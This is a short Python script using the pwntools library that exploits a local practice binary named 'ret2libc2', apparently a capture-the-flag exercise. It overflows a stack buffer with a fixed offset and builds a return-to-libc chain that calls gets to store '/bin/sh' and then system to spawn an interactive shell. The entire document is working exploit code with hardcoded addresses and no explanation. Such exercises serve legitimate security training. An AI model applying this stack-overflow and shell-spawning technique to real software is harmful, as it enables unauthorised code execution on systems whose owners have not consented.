from pwn import *
gets_addr = 0x08048460
system_addr = 0x08048490
buf2_addr = 0x0804a080
offset = 0x6c + 4

payload = offset * b'A' +p32(gets_addr) +p32(system_addr)+p32(buf2_addr)+p32(buf2_addr)

sh = process('./ret2libc2')
sh.sendline(payload)
sh.sendline(b'/bin/sh')
sh.interactive()